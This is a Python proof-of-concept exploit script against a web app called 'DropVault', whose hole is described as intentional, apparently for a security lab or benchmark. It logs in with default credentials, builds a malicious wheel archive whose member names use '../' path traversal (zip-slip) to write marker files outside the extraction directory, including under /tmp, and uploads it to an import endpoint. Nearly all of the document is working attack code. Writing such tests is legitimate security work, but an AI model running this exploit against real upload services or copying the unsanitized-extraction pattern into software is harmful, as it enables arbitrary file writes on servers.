#!/usr/bin/env python3
"""
DropVault PoC — trigger wheel.cli.unpack.unpack() via POST /import-bundle
with archive member names containing '../' (unsanitized by the application).

Usage (against local or deployed instance):
  python3 pocs/poc_import_path_traversal.py \
      --base-url http://127.0.0.1:8000 \
      --username alice --password alicepass

Notes:
  - App-level: no path validation before unpack() (intentional).
  - Runtime success of classic zip-slip write-outside-dest depends on the
    Python stdlib zipfile version in the target container (CPython >=3.4.1
    strips '..' components in ZipFile._extract_member). This PoC still
    proves the vulnerable unpack() path is exercised with malicious members.
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import io
import sys
import zipfile
from http.cookiejar import CookieJar
from urllib.parse import urljoin
from urllib.request import HTTPCookieProcessor, Request, build_opener


def build_malicious_wheel() -> bytes:
    payload = b"PWNED_BY_DROPVAULT_POC\n"
    members = {
        # Classic zip-slip style names (application does not sanitize these)
        "../../../poc_escape_marker.txt": payload,
        "../../../../tmp/dropvault_poc_pwned.txt": payload,
        "evilpkg/__init__.py": b"# evil\n",
    }
    namever = "evilpkg-1.0.0"
    dist_info = f"{namever}.dist-info"
    files = dict(members)
    files[f"{dist_info}/METADATA"] = (
        b"Metadata-Version: 2.1\nName: evilpkg\nVersion: 1.0.0\nSummary: poc\n"
    )
    files[f"{dist_info}/WHEEL"] = (
        b"Wheel-Version: 1.0\nGenerator: dropvault-poc\nRoot-Is-Purelib: true\n"
        b"Tag: py3-none-any\n"
    )
    record_lines = []
    for path, data in files.items():
        digest = hashlib.sha256(data).digest()
        b64 = base64.urlsafe_b64encode(digest).rstrip(b"=").decode("ascii")
        record_lines.append(f"{path},sha256={b64},{len(data)}")
    record_lines.append(f"{dist_info}/RECORD,,")
    files[f"{dist_info}/RECORD"] = ("\n".join(record_lines) + "\n").encode("utf-8")

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for path, data in files.items():
            zf.writestr(zipfile.ZipInfo(path), data)
    return buf.getvalue()


def multipart(fields: dict, files: dict) -> tuple[bytes, str]:
    boundary = "----DropVaultPoCBoundary7MA4YWxkTrZu0gW"
    body = io.BytesIO()
    for name, value in fields.items():
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(str(value).encode())
        body.write(b"\r\n")
    for name, (filename, content, content_type) in files.items():
        body.write(f"--{boundary}\r\n".encode())
        body.write(
            f'Content-Disposition: form-data; name="{name}"; filename="{filename}"\r\n'.encode()
        )
        body.write(f"Content-Type: {content_type}\r\n\r\n".encode())
        body.write(content)
        body.write(b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    return body.getvalue(), f"multipart/form-data; boundary={boundary}"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--base-url", default="http://127.0.0.1:8000")
    ap.add_argument("--username", default="alice")
    ap.add_argument("--password", default="alicepass")
    args = ap.parse_args()

    jar = CookieJar()
    opener = build_opener(HTTPCookieProcessor(jar))

    # Login
    login_body = f"username={args.username}&password={args.password}".encode()
    login_req = Request(
        urljoin(args.base_url, "/login"),
        data=login_body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        method="POST",
    )
    login_resp = opener.open(login_req)
    print(f"[+] login status={login_resp.status} cookies={[c.name for c in jar]}")

    wheel_bytes = build_malicious_wheel()
    print(f"[+] crafted malicious wheel ({len(wheel_bytes)} bytes)")
    print("[+] archive member names include '../' components (unsanitized by app)")

    body, ctype = multipart(
        {},
        {
            "archive": (
                "evilpkg-1.0.0-py3-none-any.whl",
                wheel_bytes,
                "application/octet-stream",
            )
        },
    )
    imp_req = Request(
        urljoin(args.base_url, "/import-bundle"),
        data=body,
        headers={"Content-Type": ctype},
        method="POST",
    )
    try:
        imp_resp = opener.open(imp_req)
        status = imp_resp.status
        final_url = imp_resp.geturl()
    except Exception as exc:  # urllib raises on some 3xx depending on handler
        status = getattr(exc, "code", None)
        final_url = getattr(exc, "url", str(exc))
        print(f"[!] import raised: {exc}")

    print(f"[+] import-bundle status={status} final_url={final_url}")
    print(
        "[*] On the server, look for logs: import_bundle start ... wheel.cli.unpack"
    )
    print(
        "[*] On CPython with zipfile '..' stripping, payload may land under "
        "workspaces/<uid>/evilpkg-1.0.0/ with '../' components removed — still "
        "proves unpack() ran on attacker-controlled member names."
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
